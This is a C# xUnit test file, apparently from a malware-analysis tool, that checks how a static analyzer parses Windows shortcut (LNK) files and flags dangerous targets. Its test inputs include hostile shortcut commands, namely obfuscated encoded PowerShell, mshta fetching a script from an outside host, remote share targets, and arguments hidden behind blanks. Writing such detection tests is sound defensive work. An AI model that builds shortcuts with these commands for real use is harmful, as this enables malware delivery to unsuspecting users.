using System.Diagnostics;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>What a Windows shortcut opens, wherever it says so.</summary>
public sealed class ShortcutFileTests
{
    /// <summary>The example of the specification, MS-SHLLINK section 3.1.</summary>
    private const string Example =
        "TAAAAAEUAgAAAAAAwAAAAAAAAEabAAgAIAAAANDp7vIVFckB0Onu8hUVyQHQ6e7yFRXJAQAAAAAAAAAAAQAAAAAAAAAAAAAAAAAAAL0AFAAfUOBP0CDqOmkQotgIACswMJ0ZAC9DOlwAAAAAAAAAAAAAAAAAAAAA" +
        "AAAARgAxAAAAAAAsOWmjEAB0ZXN0AAAyAAcABADvviw5ZaMsOWmjJgAAAAMeAAAAAPUeAAAAAAAAAAAAAHQAZQBzAHQAAAAUAEgAMgAAAAAALDlpoyAAYS50eHQANAAHAAQA774sOWmjLDlpoyYAAAAtbgAAAACW" +
        "AQAAAAAAAAAAAABhAC4AdAB4AHQAAAAUAAAAPAAAABwAAAABAAAAHAAAAC0AAAAAAAAAOwAAABEAAAADAAAAgYp6MBAAAAAAQzpcdGVzdFxhLnR4dAAABwAuAFwAYQAuAHQAeAB0AAcAQwA6AFwAdABlAHMAdABg" +
        "AAAAAwAAoFgAAAAAAAAAY2hyaXMteHBzAAAAAAAAAEB4x5RH+sdGs1ZcLca20RXsRs17In/dEZSZABNyFodKQHjHlEf6x0azVlwtxrbRFexGzXsif90RlJkAE3IWh0oAAAAA";

    private const string Cmd = @"C:\Windows\System32\cmd.exe";

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Fact]
    public void ExampleOfTheSpecification_IsRead()
    {
        var result = Analyze(Convert.FromBase64String(Example));

        Assert.Equal(("Windows Shortcut (LNK)", ThreatVerdict.Benign), (result.DetectedFileType, result.Verdict));
        Assert.Contains(@"The shortcut opens 'C:\test\a.txt'.", result.Findings);
        Assert.Contains("The shortcut was made on a computer with the name 'chris-xps'.", result.Findings);
    }

    [Theory]
    [InlineData(Cmd, "/c start run.exe", "NL-YARA-023")]
    [InlineData(Cmd, "/c p^o^w^e^r^s^h^e^l^l -e^n^c AAAA", "NL-YARA-001")]
    [InlineData(@"C:\Windows\System32\forfiles.exe", "/c calc", "NL-YARA-023")]
    [InlineData(@"C:\Tools\start.exe", "powershell.exe a.ps1", "NL-YARA-023")]
    [InlineData(@"%ComSpec%", "/c mshta.exe https://files.sign-in.cfd/a", "NL-YARA-002")]
    [InlineData(@"\\files.sign-in.cfd@SSL\share\a.exe", "", "NL-YARA-022")]
    [InlineData(@"\\45.13.7.9\share\a.pdf", "", "NL-YARA-022")]
    public void CommandOrShare_IsFound(string target, string arguments, string rule)
    {
        var result = Analyze(Shortcut(target, arguments));

        Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
        Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
    }

    /// <summary>Windows takes the first that works, and shows another one in the properties.</summary>
    [Fact]
    public void TargetIsFound_WhereverItIs()
    {
        byte[] file = Shortcut(@"C:\Reports\a.pdf", "/c calc");
        byte[] environment = [0x14, 3, 0, 0, 1, 0, 0, 0xA0, .. Fixed(Encoding.Latin1.GetBytes(Cmd), 260), .. Fixed(Encoding.Unicode.GetBytes(Cmd), 520)];
        byte[] icon = [0x14, 3, 0, 0, 7, 0, 0, 0xA0, .. Fixed([], 260), .. Fixed(Encoding.Unicode.GetBytes(@"\\45.13.7.9\share\a.ico"), 520)];

        Assert.DoesNotContain(Analyze(file).MatchedRules, r => r.RuleId == "NL-YARA-023");
        Assert.Contains(Analyze([.. file[..^4], .. environment, .. new byte[4]]).MatchedRules, r => r.RuleId == "NL-YARA-023");
        Assert.Contains(Analyze([.. file[..^4], .. icon, .. new byte[4]]).MatchedRules, r => r.RuleId == "NL-YARA-022");
    }

    [Fact]
    public void HiddenPartsOfAShortcut_MakeItSuspicious()
    {
        var file = Shortcut(@"C:\Reports\a.pdf", "");

        Assert.Equal(ThreatVerdict.Benign, Analyze(file).Verdict);
        Assert.Contains(Analyze([.. file, .. "MZ"u8, .. new byte[500], 1]).Findings, f => f.Contains("503 more bytes behind the end"));
        Assert.Contains(Analyze(Shortcut(Cmd, new string(' ', 300) + "/c calc")).Findings, f => f.Contains("behind blanks"));
        Assert.Equal(ThreatVerdict.Suspicious, Analyze(Shortcut(@"C:\a.exe", $"a{new string('\n', 300)}b")).Verdict);
    }

    /// <summary>What is not in the shortcut was not looked at.</summary>
    [Theory]
    [InlineData(@"C:\Program Files\App\app.exe", "", ThreatVerdict.Unknown)]
    [InlineData(@"C:\Reports\a.pdf", "/x", ThreatVerdict.Unknown)]
    [InlineData(@"\\fileserver\reports\a.pdf", "", ThreatVerdict.Unknown)]
    [InlineData(@"\\10.1.2.3\reports\a.pdf", "", ThreatVerdict.Unknown)]
    [InlineData("", "", ThreatVerdict.Unknown)]
    [InlineData(@"C:\Reports", "", ThreatVerdict.Benign)]
    public void WhatTheShortcutOpens_DecidesWhetherSomethingIsMissing(string target, string arguments, ThreatVerdict verdict)
    {
        var result = Analyze(Shortcut(target, arguments));

        Assert.Empty(result.MatchedRules);
        Assert.Equal(verdict, result.Verdict);
    }

    [Fact]
    public void DamagedShortcuts_AreReadWithoutFailing()
    {
        var example = Convert.FromBase64String(Example);
        Assert.All(Enumerable.Range(76, 60), length => Assert.Equal(ThreatVerdict.Unknown, Analyze(example[..length]).Verdict));

        var failures = new List<Exception>();
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor(), failures.Add);
        var random = new Random(1);
        var clock = Stopwatch.StartNew();
        for (var round = 0; round < 5000; round++)
        {
            var damaged = (byte[])example.Clone();
            for (var i = 0; i < 1 + (round % 5); i++)
            {
                damaged[random.Next(20, damaged.Length)] = (byte)(random.Next(3) == 0 ? 0xFF : random.Next(256));
            }

            analyzer.Analyze("a.lnk", damaged);
        }

        Assert.Empty(failures);
        Assert.True(clock.Elapsed < TimeSpan.FromSeconds(10), $"took {clock.Elapsed}");
    }

    private static StaticArtifactAnalysisResult Analyze(byte[] file) => Analyzer.Analyze("a.lnk", file);

    /// <summary>A shortcut whose target is only a relative path, which can be any text.</summary>
    private static byte[] Shortcut(string target, string arguments)
    {
        static byte[] Text(string value) => [.. BitConverter.GetBytes((ushort)value.Length), .. Encoding.Unicode.GetBytes(value)];
        const byte relativePath = 8, withArguments = 0x20, unicode = 0x80;
        byte[] header = [0x4C, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46, relativePath | withArguments | unicode, .. new byte[55]];
        return [.. header, .. Text(target), .. Text(arguments), .. new byte[4]];
    }

    private static byte[] Fixed(byte[] value, int length) => [.. value, .. new byte[length - value.Length]];
}
